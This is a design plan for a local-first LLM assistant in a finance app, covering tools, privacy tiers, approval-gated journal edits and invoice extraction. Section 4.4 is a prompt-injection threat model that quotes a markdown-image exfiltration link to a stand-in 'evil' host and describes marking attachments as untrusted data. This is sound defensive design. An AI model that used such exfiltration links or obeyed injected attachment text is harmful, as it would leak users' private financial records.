# Plan 49: AI assistant (research spike and proposal)

Status: **building** (from 2026-11-27, uncommitted on branch
`2026-11-26-private-ai`). Research 2026-11-26; first review folded in
2026-11-27. Decisions are in the table below and override the body. WP1
spike results are in §2.4; build progress and what changed while building
are in §13. No questions open.

## Summary

- **What it is.** An optional assistant panel (`mod+j`) that can answer
  hledger and Ledgeline questions, read attached PDFs and emails, analyze the
  books with a small fixed set of tools, build tables and charts from exact
  data, and propose journal changes that the user approves, and can undo, as
  one changeset.
- **Off means absent.** With no provider configured, no button, menu item,
  shortcut or doc link shows it exists. Settings is the one place that says
  it's off and how to turn it on (A1).
- **Local first.** The default and recommended provider is an
  OpenAI-compatible local server (llama.cpp `llama-server`, Ollama, LM Studio,
  vLLM). Hosted providers (OpenAI, Anthropic, Gemini, OpenRouter) are
  supported, but start in **help only** mode: they see the docs and the
  question, not the books, until the user raises the provider's data access
  explicitly (§4).
- **The model never touches the machine.** There is no shell, no general
  filesystem, no network tool. Every tool is a Rust function inside
  `ledgeline-server` that goes through the existing vault (books folder only,
  symlink-refusing) or the existing `hledger.rs` choke point (argv only, an
  allowlist of read-only commands, `--no-conf`, timeouts).
- **The model never types a number the user is asked to trust.** Tables and
  charts are rendered from *datasets*: tool results kept server-side with exact
  `Dec` amounts, transformed by a fixed set of deterministic operations
  (filter, group, pivot, compare periods, top-N). The model picks the
  operations and the chart; Rust does the arithmetic (§6).
- **No write without approval, and every approved write can be undone.** The
  model can only *propose* a changeset. Ledgeline applies it to an in-memory
  copy of the vault, re-parses, runs `hledger check`, checks any invariants the
  proposal declares ("net worth by month is unchanged"), and shows a per-file
  diff. Approval writes it through the normal conditional-write path and keeps
  the pre-images, so **Undo changeset** restores the files byte for byte if
  nothing else changed them since (§7).
- **Library.** `genai` (pinned) for the provider wire protocols, behind a
  small `ChatProvider` trait of ours, so rig or async-openai could replace it
  in one file (§2). The agent loop (tool dispatch, approval gates, budgets,
  datasets) is ours, because that's where the privacy and correctness rules
  live.
- **Effort.** Roughly 6–7 weeks in nine work packages (§10), shippable after
  WP4 (help + read-only Q&A, local only).

## Decisions

Patrick's first review, 2026-11-27. These override anything below.

| #   | Decision                                                                                                                                                                   |
| --- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| A1  | Not configured: Settings says the assistant is off and how to set it up. Nothing outside Settings hints at it.                                                             |
| A2  | Profiles live in the global `ui-prefs.toml [ai]`. `ledgeline.toml [ai]` may pick a profile or set `enabled = false` for that ledger.                                        |
| A3  | Undo keeps the last N changesets (N = 50 to start), oldest dropped first. They are kept across restarts, so a change made before quitting can still be undone.          |
| A4  | Chat history is memory only, gone on quit. Revisit only if a storage location comes up that Patrick likes.                                                                 |
| A5  | **Excel export is the main way to save results** (§6.3). Repeatable report recipes are wanted too, stored in the global config directory, never in the books folder.     |
| A6  | No git integration. Undo through pre-images is the only history.                                                                                                           |
| A7  | Hosted profiles may be raised to `propose`, but it's discouraged: the default stays `help`, and raising it shows the strongest warning in the app.                          |
| A8  | Shortcuts: `mod+j` toggles the panel, `g a` opens the full view.                                                                                                           |
| A9  | Invoices and receipts are tables. PDF and email extraction must keep line items, quantities and amounts in their rows and columns, not flatten them to prose (§8.1).     |
| A10 | A proposal that fails any check (built-in or one of its own declared invariants) cannot be approved. No "Approve anyway". The only ways forward are sending it back to the model or discarding it (§7.3). |

---

## 1. The ask (Patrick, 2026-11-26)

Four use cases, in rising order of risk:

1. **Help.** How do I do X in Ledgeline or hledger; write me a shell script
   that does Y with them. Needs the hledger and Ledgeline docs, and a system
   prompt that explains where the assistant is and what it can do.
2. **Extract.** Read a PDF or an email (a receipt, an Apple invoice) and turn
   it into a transaction, or into a split of an existing one ("this $41.97
   Apple charge is iCloud + an app + a movie").
3. **Analyze.** Answer questions about the books, by running hledger reports
   and Ledgeline endpoints and combining their results. Build ad hoc reports
   and charts the user can look at, navigate, save and download (xlsx, image).
   "Where does the money on this card go?", "Why are we over budget?"
4. **Change.** Make edits with per-change approval, and roll them back. The
   hard example: move a house from `assets:home` + `assets:home:cost` +
   `assets:home:unrealized` to a commodity with `P` prices, rewriting the
   chart of accounts, opening entries and every unrealized-gain entry.

Constraints: strong privacy and correctness bent. No arbitrary execution. Only
hledger, Ledgeline and the books folder. Tools like grep are built in, not
shelled out. No change without confirmation. Use popular, maintained libraries
for the LLM wire protocols.

## 2. Libraries

Surveyed 2026-11-26 from crates.io and GitHub API data and by reading the
source. Feature claims come from source and READMEs and haven't been run yet;
WP1 is the spike that checks them.

### 2.1 LLM client crates

| Crate            | Latest (date)       | Stars | License    | Downloads (all / 90 d) | Maintainers                 | Verdict                              |
| ---------------- | ------------------- | ----- | ---------- | ---------------------- | --------------------------- | ------------------------------------ |
| `genai`          | 0.7.5 (2026-11-14)  | 953   | MIT/Apache | 671k / 335k            | 1 main dev, 81 contributors | **Use**, behind our trait           |
| `rig-core`/`rig` | 0.47.1 (2026-11-25) | 9.3k  | MIT        | 4.8M / 2.4M            | 0xPlaygrounds, 100+         | Fallback; too much churn to depend on directly |
| `async-openai`   | 0.43.0 (2026-11-01) | 2.0k  | MIT        | 11.5M / 3.8M           | individual                  | Low-level escape hatch (OpenAI shape only) |
| `ollama-rs`      | 0.3.6 (2026-07-24)  | 1.1k  | MIT        | 602k                   | individual                  | Ollama only; not needed             |
| `llm` (graniet)  | 1.3.8 (2026-04-19)  | 367   | MIT        | 137k                   | individual                  | No release in 7 months              |
| `langchain-rust` | 8.0.0 (2026-11-03)  | 1.4k  | MIT        | 166k                   | individual                  | Heavy, framework-shaped; skip       |
| `swiftide`       | 0.34.0 (2026-11-06) | 805   | MIT        | 87k                    | bosun-ai                    | RAG pipeline framework; overkill    |
| `rmcp`           | 3.12.0 (2026-11-26) | 4.2k  | Apache-2.0 | 55.7M                  | MCP org (official)          | Only if we ever serve MCP (§11)     |

Neither OpenAI nor Anthropic publishes an official Rust SDK.

**Why genai.**

- It is a client, not a framework. It speaks each provider's native
  protocol (OpenAI Chat and Responses, Anthropic, Gemini, Ollama, OpenRouter)
  and any OpenAI-compatible base URL through a `ServiceTargetResolver`, so
  `llama-server`, LM Studio and vLLM need no special code.
- It has what we need and no more: streaming, tool calls (also while
  streaming), JSON-schema response formats, and binary attachments (images,
  PDFs for providers that take them).
- Breaking releases come about every five months (0.6 in May 2026, 0.7 in
  October), against rig's ~20 breaking minors in 2026 (its MIGRATING.md is
  over 10,000 lines).
- It uses reqwest 0.13 with rustls, which is the version and TLS stack
  `ledgeline-server` already has (aws-lc-rs is already in our lockfile), so it
  adds no second HTTP or TLS stack. We can hand it our own `reqwest::Client`.

**Why not rig, which has more features.** Its agent loop (`max_turns`,
streaming tool loops, structured output via a synthetic tool) is the part we
must own anyway: tier enforcement, approval gates, dataset interception and
context budgets all live inside the loop. Taking rig for its providers alone
means taking its churn for little gain.

**Risks and how we contain them.**

- *Bus factor:* genai is one developer (992 of the commits). Contained by our
  own `ChatProvider` trait (one file implements it), so switching to rig or to
  async-openai plus a hand-written Anthropic adapter is a one-module change.
- *Pin exact versions* (`=0.7.5`), as we do for calamine, and upgrade
  deliberately.
- *Provider drift* (new message shapes, reasoning blocks) is genai's problem
  until it isn't; the fake provider in our tests keeps our side honest.

Our trait, roughly:

```rust
#[async_trait]
pub trait ChatProvider: Send + Sync {
    fn capabilities(&self) -> Capabilities; // tools, vision, json_schema, context window
    async fn chat_stream(
        &self,
        req: ChatRequest,              // messages, tool specs, optional response schema
        cancel: CancellationToken,
    ) -> Result<BoxStream<'static, Result<ChatEvent, ProviderError>>, ProviderError>;
}
```

`ChatEvent` is ours (text delta, tool call, usage, done), so nothing past
`provider.rs` sees a genai type.

### 2.2 What the local servers actually support

- **Chat Completions is the common protocol.** llama.cpp has `/v1/responses`,
  but it only converts the request to Chat Completions. Target Chat
  Completions for every local server.
- **Tool calling in llama.cpp.** `--jinja` is now on by default. Native
  tool-call parsers exist for Llama 3.1–3.3, Qwen 2.5 / Hermes 2–3, Mistral
  Nemo, Functionary, Command R7B and GPT-OSS; other models use a weaker generic
  format, and the docs call DeepSeek R1 reluctant to call tools. Parallel tool
  calls are opt-in. The settings page recommends model families per tier,
  from our eval results (§10), not from vendor claims.
- **Structured output.** llama.cpp enforces `response_format: json_schema`
  with a grammar, and Ollama's compat endpoint accepts it too. **The spike
  found that this grammar can make output worse** (§2.4), so structured
  output goes through a tool call (proposals and extractions are tools
  anyway) and Rust validates the arguments strictly. `response_format` is not
  sent by default.
- **Vision.** llama.cpp takes images when started with `--mmproj` (still
  marked experimental; Gemma 3/4, Qwen 2/2.5 VL and others). Ollama's compat
  endpoint takes base64 images, not image URLs. `/v1/models` on llama.cpp
  reports input modalities, which feeds `Capabilities`.
- **No local server accepts a PDF.** We extract text, or render pages to
  images, ourselves (§8). Only hosted providers get a native PDF part, and only
  above `help` tier or when the user attaches it.
- **Cancellation** is dropping the stream (a `CancellationToken` selected in
  the loop). llama.cpp's `/control` endpoint is not cancellation.

### 2.3 Attachments

| Crate                   | Latest (date)       | License         | Pure Rust            | Use                                          |
| ----------------------- | ------------------- | --------------- | -------------------- | -------------------------------------------- |
| `objc2-pdf-kit`         | 0.3.2 (2025-10)     | Zlib/MIT/Apache | Apple PDFKit         | **macOS + iOS**: text and page rendering, no new native deps |
| `pdf-extract`           | 0.12.1 (2026-09-16) | MIT             | Yes (on lopdf)       | Linux and tests; panics on bad input (catch_unwind) |
| `lopdf`                 | 0.47.0 (2026-11-04) | MIT             | Yes                  | Already in our lockfile                     |
| `mail-parser` (Stalwart)| 1.0.2 (2026-11-23)  | Apache/MIT      | Yes, no deps         | **Email** (`.eml`, MIME, nested attachments) |
| `pdfium-render`         | 0.9.6 (2026-11-21)  | MIT/Apache      | No (PDFium binary)   | Rejected: a binary to ship per platform     |
| `mupdf`                 | 0.8.0 (2026-06-22)  | AGPL-3.0        | No (C)               | Rejected: heavy C build                     |
| `oxidize-pdf`           | 5.6.1 (2026-11-16)  | MIT             | Mostly               | Rejected: one developer, fast churn         |

### 2.4 Spike results (WP1, 2026-11-27)

Everything below was run, not read. Probe: a throwaway crate on
`genai =0.7.5` (default features off, `rustls-tls`) with three fake tools
(`list_accounts`, `hledger_balance`, `search_docs`) and an invented Apple
invoice (iCloud+ $2.99, Things 3 $9.99, Arrival (HD) $14.99, tax $2.24, total
$30.21) as markdown, as flattened column-order text, and as a PNG. Models:
`gemma4:31b` on Ollama 0.40.18 (native adapter and its `/v1` OpenAI-compatible
endpoint), and a 30B Q4_K_M GGUF with a vision projector on `llama-server`
(nixpkgs llama.cpp, build 12110) through genai's OpenAI adapter with a custom
endpoint. Mac, 64 GB. No real books were read.

**Dependency and build**

| Check                                         | Result                                                                                 |
| --------------------------------------------- | -------------------------------------------------------------------------------------- |
| New crates in `ledgeline`'s normal tree       | 24 (mostly derive/proc-macro helpers, plus `h2`). No second HTTP or TLS stack.        |
| `serde_json/preserve_order` switched on       | **Yes, for the whole build** (genai enables it). Not on today.                         |
| tokio `test-util` switched on in release      | **Yes** (genai lists it in normal dependencies). Not on today.                         |
| `cargo test --workspace` with genai on        | **4,926 passed, 0 failed.** Web unit, e2e and `just test-integration` not yet run.     |
| iOS (`ledgeline-ffi --features mobile`)       | Builds for `aarch64-apple-ios` and `aarch64-apple-ios-sim`.                            |
| Release binary size                           | Not measured: with nothing calling genai yet, LTO strips it. Measure in WP2.          |

The two leaked features are acceptable (tests pass; `test-util` only adds
unused clock APIs) but untidy. WP1 runs the web and e2e suites with the
feature on before merging. No upstream PR (Patrick, 2026-11-27).

**Behaviour**

| Test                                           | gemma4 / Ollama native | gemma4 / Ollama `/v1` | 30B / llama-server |
| ---------------------------------------------- | ---------------------- | --------------------- | ------------------ |
| Streaming text                                 | pass                   | —                     | pass               |
| Multi-step tool loop (3 turns, cites numbers)  | pass                   | pass                  | pass               |
| Extract: table text + `response_format` schema | 3/3                    | pass                  | **0/3**            |
| Extract: table text + forced tool call         | 3/3                    | —                     | 3/3                |
| Extract: table text + schema in prompt only    | 3/3                    | —                     | 3/3                |
| Extract: flattened column-order text           | **0/3**                | —                     | **0/1**            |
| Extract: PNG to vision                         | pass                   | pass                  | **fail** (1 line)  |
| Cancel (drop stream)                           | pass                   | pass                  | pass; server logged `cancel task` and stopped within ~40 ms |

Time to first token was 0.5–2 s; an extraction took 20–48 s on these 30B
models.

**What this changes in the design**

1. **genai is fit for purpose.** The same code drove Ollama natively, Ollama
   as OpenAI-compatible, and llama-server, including streamed tool calls,
   images and cancellation. No adapter code of our own was needed beyond a
   `ServiceTargetResolver` for the endpoint.
2. **Don't rely on server-side constrained decoding.** On llama-server the
   grammar-constrained run produced `">$2.99"` amounts and put every line in
   the first enum value; the same prompt without the grammar was perfect. A
   raw `curl` reproduced it, so it is the server/model, not genai. With gemma
   the grammar was fine. So: structured output via tool calls, strict
   validation in Rust, feed errors back for a retry.
3. **Validate strictly; never "clean up" model output.** Amounts arrived with
   stray prefixes (`，14.99`, `>$2.99`), and a schema asking for
   `YYYY-MM-DD` got `"Mar 14, 2026"`. Rust parses amounts and dates with the
   journal's own parsers and rejects anything else, rather than stripping
   characters until something parses.
4. **Tables must stay tables (A9), and the arithmetic check is not enough on
   its own.** From flattened text gemma rotated the prices (iCloud $14.99,
   Things $2.99, Arrival $9.99) on 3 of 3 runs. The rotated lines still sum to
   the subtotal, so "lines sum to subtotal, subtotal + tax = total" passes. A
   permutation can only be prevented upstream, by handing the model rows.
   §8.1's table rebuilding is a requirement, not a nicety.
5. **Vision quality varies by model** (one of two read the invoice). The
   settings page shows per-model results from `just ai-eval`, and a scan with
   a model that fails the vision eval gets a warning, not silence.
6. **Capabilities are discoverable.** llama-server's `/v1/models` reports
   `capabilities: ["completion", "multimodal"]`; Ollama has `/api/show`.
   `Capabilities` reads these instead of asking the user.

## 3. Where it runs

The agent loop lives in **`ledgeline-server`, behind a new `ai` cargo
feature** (default on for desktop and headless, decided separately for iOS,
§11). Not in the webview:

- API keys never reach JavaScript. They live in the keychain through the same
  `SecretStore` bank sync uses (plan 43).
- Tools call core functions and the router's own handlers directly, so every
  existing validation, redaction and conditional-write rule applies unchanged.
- The iOS host runs the same router in-process, so the same code serves it.

New module `crates/ledgeline-server/src/ai/`:

| Module        | Owns                                                                          |
| ------------- | ----------------------------------------------------------------------------- |
| `provider.rs` | Our `ChatProvider` trait and its one implementation over the chosen crate.   |
| `config.rs`   | Provider profiles (endpoint, model, data access tier), read from prefs.       |
| `session.rs`  | A conversation: messages, tool calls, datasets, proposals, token budget.     |
| `agent.rs`    | The loop: send, stream, dispatch tool calls, enforce gates and limits.        |
| `tools/`      | One file per tool family (§5). Each declares its tier and JSON schema.        |
| `datasets.rs` | Dataset store and the transform operations (§6).                              |
| `changeset.rs`| Proposals, staging on a `MemVault` overlay, invariants, apply, undo (§7).     |
| `attach.rs`   | PDF / email / image ingestion (§8).                                           |
| `docs.rs`     | Docs index and section retrieval for hledger and Ledgeline manuals (§9).      |
| `prompt.rs`   | System prompt assembly.                                                       |

HTTP surface (all token-guarded like every other route):

| Route                                   | Purpose                                                       |
| --------------------------------------- | ------------------------------------------------------------- |
| `GET /api/ai/status`                    | Configured? Which profiles? Drives "show or hide everything". |
| `POST /api/ai/sessions`                 | Start a session with a profile.                               |
| `POST /api/ai/sessions/{id}/messages`   | Send a user message (and attachment ids).                     |
| `GET /api/ai/sessions/{id}/events`      | SSE stream of deltas, tool calls, datasets, proposals.        |
| `GET /api/ai/sessions/{id}/events?after=N` | Polling fallback for the iOS in-process router (no SSE).   |
| `POST /api/ai/sessions/{id}/cancel`     | Abort the current turn.                                       |
| `POST /api/ai/attachments`              | Upload a file; returns extracted text and an id.              |
| `GET /api/ai/datasets/{id}`             | Rows for the table / chart views, windowed like the journal.  |
| `POST /api/ai/proposals/{id}/approve`   | Apply (all, or a selected subset of entries).                 |
| `POST /api/ai/changesets/{id}/undo`     | Restore pre-images.                                           |

## 4. Providers, privacy and data access tiers

### 4.1 Profiles

A profile is: a name, a kind (`openai-compatible`, `openai`, `anthropic`,
`gemini`, `openrouter`), a base URL, a model id, an optional key (keychain),
and a **data access tier**. Profiles live in the global `ui-prefs.toml` under
`[ai]` (machine-wide, like other prefs; never in `ledgeline.toml`, so books
folders shared through git or iCloud never carry someone's endpoint), with an
optional per-ledger `ledgeline.toml [ai] profile = "…"` override or
`enabled = false` for a ledger the user never wants an assistant near (A2).

A URL counts as **local** when its host is loopback, a private range
(RFC 1918, `fc00::/7`), or a `.local`/`.lan`/Tailscale name the user marks as
theirs. Everything else is **hosted**. The classification is shown, not
guessed silently: the profile editor says "This server is on your network" or
"This is a third-party service: your messages leave this machine".

### 4.2 Tiers

| Tier         | What the model may see / do                                                      | Default for       |
| ------------ | -------------------------------------------------------------------------------- | ----------------- |
| `help`       | Docs tools, the question, attachments the user adds. No journal tools.          | hosted profiles   |
| `read`       | + journal read tools (files, grep, hledger, reports, entries, datasets).         | —                 |
| `propose`    | + proposal tools. Writes still need approval per changeset.                       | local profiles    |

- The tier is enforced in Rust: the tool list sent to the model is filtered
  by tier, and a call to a tool outside the tier is refused even if a model
  invents it. A model can't talk its way up a tier.
- Raising a hosted profile above `help` shows a one-time disclaimer naming
  the provider and what leaves the machine ("transactions, payees, amounts and
  account names that the assistant reads to answer you"), with the provider's
  own data retention link. Raising it to `propose` is allowed but discouraged
  (A7): a second warning says a third party's model would be choosing edits to
  the books, and recommends a local model for changes.
- **Per-turn visibility.** Every tool result shows in the chat as a collapsed
  "Sent to *provider*: 214 rows from `hledger register …`" line, expandable to
  the exact bytes sent. For hosted profiles this is on by default.
- **Pseudonymization** (replace payees and account names with stable tokens
  before sending, map back on the way in) is attractive but is a project of
  its own: amounts and dates still leak, models reason worse over `PAYEE_17`,
  and the reverse mapping has to be perfect for proposals. Deferred; recorded
  in §11.

### 4.3 What else never leaves

- Absolute paths: tool results go through `redact.rs` (already does this for
  hledger diagnostics), so the model sees `2025.journal`, never
  `/Users/…/finances/2025.journal`.
- No telemetry, no "improve the model" calls, no auto-titles of chats sent to a
  second model.
- Chat transcripts are held in memory only and are gone on quit (A4).

### 4.4 Untrusted input and exfiltration

Emails and PDFs are attacker-controlled text that goes straight into the
model's context (prompt injection). The design assumes the model can be fully
hijacked by an attachment and still limits the damage:

- No tool reaches the network. A hijacked model can't send data anywhere the
  provider didn't already see.
- The chat renders model markdown **without remote images, iframes or
  auto-followed links** (the classic exfil channel: `![](https://evil/?q=…)`).
  The SPA's CSP already blocks remote images; the renderer strips them anyway.
  Links are shown as text with the full URL, opened only on click through the
  existing external-link allowlist prompt.
- Writes are proposals; a human sees the diff.
- Attachment text is wrapped in a delimited block the system prompt names as
  untrusted data, which helps a little with good models and not at all with
  bad ones; the gates above are the real defense.

## 5. Tools

Small, fixed, typed. Local models get worse quickly as the tool list grows,
so the whole catalog is about 15 tools, and a turn only sees its tier's subset.
Every tool returns compact, paginated results with a `truncated` flag and a
continuation token, sized to the profile's context window (a 16k-context local
model gets 50 rows, not 5,000).

### 5.1 Docs (`help` tier)

| Tool            | Does                                                                              |
| --------------- | --------------------------------------------------------------------------------- |
| `search_docs`   | Keyword (BM25) search over hledger manual sections and Ledgeline `docs/` pages. |
| `read_doc`      | One section by id, paginated.                                                    |
| `hledger_usage` | `hledger CMD --help` for a command (embedded, offline).                          |

### 5.2 Books, read (`read` tier)

| Tool               | Does                                                                                     |
| ------------------ | ---------------------------------------------------------------------------------------- |
| `list_files`       | Files in the books folder (journals, rules, CSVs, `ledgeline.toml`), sizes, kinds.      |
| `read_file`        | A line range of one file in the books folder, through the vault.                        |
| `grep`             | Regex (the `regex` crate: linear time, no backtracking blow-ups) over books files.     |
| `hledger`          | Run an allowlisted read-only hledger command (below). Returns a dataset.                |
| `ledgeline_report` | Balance sheet, income statement, cash flow, budget, insights, subscriptions, holdings. |
| `find_entries`     | Journal rows for a Ledgeline/hledger query, with indexes the proposal tools can cite.   |
| `accounts`         | Account tree with declared/inferred types.                                              |

**`hledger` allowlist.** Commands: `balance`, `register`, `aregister`,
`print`, `balancesheet`, `incomestatement`, `cashflow`, `balancesheetequity`,
`accounts`, `payees`, `descriptions`, `tags`, `commodities`, `prices`,
`stats`, `activity`, `check`, `roi`. Arguments are a structured object
(`{command, query: [..], period, depth, interval, valuation, pivot, …}`), not
a string, mapped onto argv by us. We always add `--no-conf`, `-f <main>`,
`-O csv` or `-O json`. Refused outright: `-f`, `--file`, `-o`/`--output-file`,
`--rules`, `--conf`, `add`, `import`, `close` writing, `run`, `repl`, addons.
Desktop and headless only (the `external-tools` feature); the iOS build answers
"not available on this device" and the model falls back to `ledgeline_report`.

### 5.3 Results (`read` tier)

| Tool            | Does                                                                                       |
| --------------- | ------------------------------------------------------------------------------------------ |
| `transform`     | Run dataset operations (§6) and return a new dataset id plus a short preview.            |
| `show_table`    | Put a dataset in the results pane as a navigable table.                                   |
| `show_chart`    | Put a dataset in the results pane as one of the built-in chart kinds.                     |

### 5.4 Changes (`propose` tier)

| Tool                | Does                                                                                   |
| ------------------- | -------------------------------------------------------------------------------------- |
| `propose_changes`   | A changeset of typed edits (§7.1) with a title, rationale and optional invariants.    |
| `revise_proposal`   | Replace a pending proposal after the user's comments or a failed validation.          |

There is deliberately no `write_file`. A proposal is the only way to change
anything, and it's always a list of typed edits the existing editors know how
to apply.

## 6. Datasets, tables and charts

The answer to use case 3, and the main correctness rule for it.

### 6.1 Datasets

Every data tool result (`hledger`, `ledgeline_report`, `find_entries`) is
stored in the session as a **dataset**: typed columns (`date`, `account`,
`payee`, `text`, `amount` as exact `Dec` + commodity, `int`), rows, and its
**provenance** (the tool call that made it, the journal snapshot generation).
The model gets back an id, the column list, the row count and a small preview,
not the whole table.

`transform` takes a dataset id and a pipeline of operations, each
deterministic and computed in Rust with exact decimals:

`filter` (column predicates), `select`, `group_by` + `sum`/`count`/`avg`/
`min`/`max`, `pivot` (rows × period columns), `compare` (two datasets or two
periods: delta, % change, new/vanished keys), `top_n` (with an "other"
bucket), `sort`, `running_total`, `join` (on a key column), `bucket_dates`
(week/month/quarter/year).

That's enough for "this card by category by month", "top 10 payees that grew
year over year", and "budget line vs. last three months' average". Anything it
can't express, the model answers in prose and says it couldn't build the table.

### 6.2 Showing results

A results pane beside the chat (or a full-width view, `g a`), with tabs, one
per `show_*` call:

- **Table**: the dataset with sortable columns, the existing number
  formatter, row-click to the journal filtered to that row's
  account/payee/period (because each row knows its provenance).
- **Chart** kinds, all LayerChart and the existing chart styling (load the
  `dataviz` skill before building them): `bar`, `stacked_bar`, `line`,
  `area`, `pie` (≤ 8 slices, else refused in favor of bar), `waterfall`
  (for "what moved the total"), `table+sparkline`. The model chooses a kind
  and maps columns to x / y / series; it cannot supply values or colors.
- **Provenance footer** on every view: "From `hledger balance expenses
  -M --pivot payee date:2026` → group by payee → top 10." One click copies the
  hledger command so the user can rerun it themselves.

### 6.3 Saving and exporting

- **Export to Excel** is the primary "save" (A5): every table and chart view
  has the same Export button the reports have, through the existing `exceljs`
  path. One sheet per dataset, amounts as real numbers with the ledger's
  number formats (not text), and the provenance (tool calls, transforms,
  hledger command) on a notes sheet. A chart also downloads as PNG/SVG.
- **Repeatable reports**: saving a view stores its *recipe* (tool calls +
  transforms + view spec), not the numbers, so it reruns against today's books
  without the model. Recipes go in one file in the global config directory
  beside `ui-prefs.toml` (A5), each tagged with the ledger it was made on.
  Rerunning one on a ledger missing its accounts says which are missing
  instead of showing an empty table.

### 6.4 Numbers in prose

The model will still write numbers in its answer text. A cheap check marks
any amount in the reply that doesn't appear in a dataset of this session
("not from your books" dotted underline). It won't catch everything; it
catches the worst case, an invented total.

## 7. Proposals, approval and undo

### 7.1 Edit vocabulary

A proposal is a list of typed edits. Each maps onto an editor that already
exists and already verifies by re-parse:

| Edit                          | Backed by                                                        |
| ----------------------------- | ---------------------------------------------------------------- |
| `add_transaction`             | `JournalEditor::add_transaction` (`DateOrdered`)                 |
| `edit_transaction` (ops)      | `edit.rs` ops incl. `ReplacePostings`, `SetText`                |
| `delete_transaction`          | the existing delete path                                         |
| `split_posting`               | `ReplacePostings` on one posting                                 |
| `rename_account`              | `accounts.rs` (declarations + every posting)                     |
| `declare_account` / `_commodity` | `accounts.rs`, commodity directives                           |
| `add_price` (`P` lines)       | the prices writer (plan 41, date-ordered inserts)                |
| `add_rule` / `edit_rule`      | `rules/` (import rules), `auto.rs` (auto-postings)               |
| `bulk` (query + op)           | §7.4                                                             |

Each edit references transactions by index **and** a content fingerprint
(the source text hash at the snapshot the model read), so an edit aimed at a
transaction that changed since is rejected, not misapplied.

### 7.2 Staging and validation

Before the user sees anything:

1. Apply every edit to a `MemVault` overlay of the current snapshot.
2. Re-parse the whole journal from the overlay. A parse failure is fed back
   to the model (`revise_proposal`), up to N attempts, then shown as failed.
3. Run `hledger check` (balanced, assertions, plus `accounts` / `commodities`
   if the ledger is strict) against the overlay, when hledger is available.
4. Evaluate the proposal's declared **invariants** (below) against the
   overlay and the current snapshot.
5. Render a per-file unified diff and a per-transaction before/after card.

**Invariants** are the defense against a bad model doing a big refactor.
The proposal states what should *not* change, in a fixed vocabulary Ledgeline
evaluates itself:

- `balance_unchanged(query, dates)`, for example net worth at every month end;
- `register_unchanged(query)`;
- `transaction_count(delta)`;
- `only_accounts_touched([..])`;
- `postings_sum_unchanged(query)`.

Ledgeline also adds its own invariants that every proposal gets: no file
outside the books folder, no file not already in the include graph unless the
edit adds the `include`, no change to a transaction the proposal doesn't list.

### 7.3 Approval

The proposal card shows the title, the model's rationale, the invariant
results (green/red), the check results, and the diff. The user can approve
all, approve a selected subset (each entry is independent unless the
proposal groups them), or send comments back.

**A failed check blocks approval (A10).** If the journal doesn't parse,
`hledger check` fails, a built-in invariant breaks, or any invariant the
proposal declared is red, there is no Approve button and no override. The
card shows what failed (for an invariant, the months or accounts that differ
and by how much) and offers **Send back** (the failure goes to the model as a
`revise_proposal` request, with any comment the user adds) and **Discard**.
When the model declared the wrong invariant (it promised "no balances
change" for a change that is meant to move money), the fix is the same:
the user says so, the model revises the proposal with the right invariants,
and it is staged and checked again from scratch.

Approval writes through the normal path (conditional on the revisions the
staging read; a file changed in between is a conflict and the proposal
re-stages) and the snapshot reloads.

### 7.4 Undo

Every applied changeset records, per file, the pre-image bytes and the
post-write `Revision`, in the app's data directory (never in the books
folder). The last 50 are kept, across restarts; older ones are deleted (A3).

**Undo changeset** restores each file's pre-image only if its current revision
is still the post-write one. If the user (or sync, or another app) changed the
file since, undo stops and shows what changed, rather than silently clobbering
newer work. A changeset list (most recent first) in the assistant view makes
any of the last N undoable in order. There is no git integration (A6).

### 7.5 Big refactors

Hundreds of per-transaction edits generated token by token by a weak model is
where errors come from. So for large changes the model proposes a **bulk
edit**: a query that selects transactions (Ledgeline query syntax), plus one
operation applied to each match by Rust:

- `rename_posting_account(from, to)`
- `drop_postings(account)` with a rebalancing rule
- `replace_postings(account, template)` where the template can reference the
  matched posting's amount and date
- `move_amount_into_price(account, commodity)`: turn an unrealized-gain
  posting into a `P` price for the commodity on that date (the house case)

The preview still lists every affected transaction and the invariants still
apply, so the user sees all 140 changes, but the model only had to get one
query and one operation right.

**The house walkthrough.** User: "track the house as a commodity HOUSE with
prices instead of the unrealized account." The model reads the account tree,
greps `assets:home:unrealized`, and proposes:

1. `declare_commodity HOUSE` (and `type: realestate` per plan 47/48 tags);
2. edit the purchase: `assets:home:cost $500,000` →
   `assets:home 1 HOUSE @ $500,000`;
3. bulk: every transaction touching `assets:home:unrealized` → remove the
   pair, add `P <date> HOUSE <new value>` where the new value is the running
   value at that date;
4. close `assets:home:unrealized` and `assets:home:cost` in the account file;
5. invariants: `balance_unchanged(assets, every month end, valued -V)`,
   `balance_unchanged(liabilities, every month end)`,
   `only_accounts_touched([assets:home*, equity:*unrealized*])`.

The user sees one proposal, 40-odd edits, two green invariants, one diff.
If the invariant is red, the per-month table shows exactly which month
diverged and by how much. Market-value net worth is the thing that must not
change; cost-basis reports *will* change and the card says so.

## 8. Attachments (PDF, email, images)

- **Email** (`.eml`, dropped or pasted): parse with `mail-parser`; send
  headers (from, date, subject), the body, and the list of attachments;
  nested PDFs go through the PDF path. An HTML body keeps its tables (§8.1);
  the plain-text part is used only when there is no HTML part.
- **PDF**: extract the text layer locally. On macOS and iOS through PDFKit
  (`objc2-pdf-kit`), which also renders pages to images; elsewhere and in
  tests through `pdf-extract` (surveyed in
  `docs/development/pdf-extraction.md`; it panics on malformed input, so it
  runs under `catch_unwind` with size and page limits). Hosted providers that
  accept PDFs natively may get the file itself instead, if the user chooses.
  If there is no text layer and the model accepts images, send page images;
  otherwise say the PDF is a scan and this model can't read it.
- **Images**: sent as-is only to models that declare vision support.
- Extraction is local in every case. Only the extracted text (or images) goes
  to the model, and for a hosted profile the user sees exactly what before
  it's sent (attachment chip → preview).
- Use case 2's output is a normal proposal (`add_transaction` or
  `split_posting`), so it gets the same staging, diff and undo.

### 8.1 Keeping tables intact (A9)

An Apple invoice is a table: item, type, quantity, price, then subtotal, tax
and total. Flatten it to a run of words and even a good model starts pairing
the wrong price with the wrong item. So extraction keeps the rows and columns
and hands the model a table, not prose.

- **PDF with a text layer.** Plain text extraction is not enough. Both
  extractors expose glyph positions (PDFKit through per-character bounds and
  line selections, `pdf-extract` through its `OutputDev` callbacks), so we
  rebuild rows and columns ourselves with the method
  `docs/development/pdf-extraction.md` already worked out for bank
  statements: group glyphs into words, partition by page, seed column edges
  from the header row, place numeric cells by their right edge and text cells
  by their left. The model receives each detected table as a markdown table
  plus the text outside it (vendor, dates, invoice number).
- **Scanned PDF or a photo.** No text layer means no positions. Rendered page
  images go to a vision model, which reads invoice tables well. A model without
  vision gets an honest "can't read this scan".
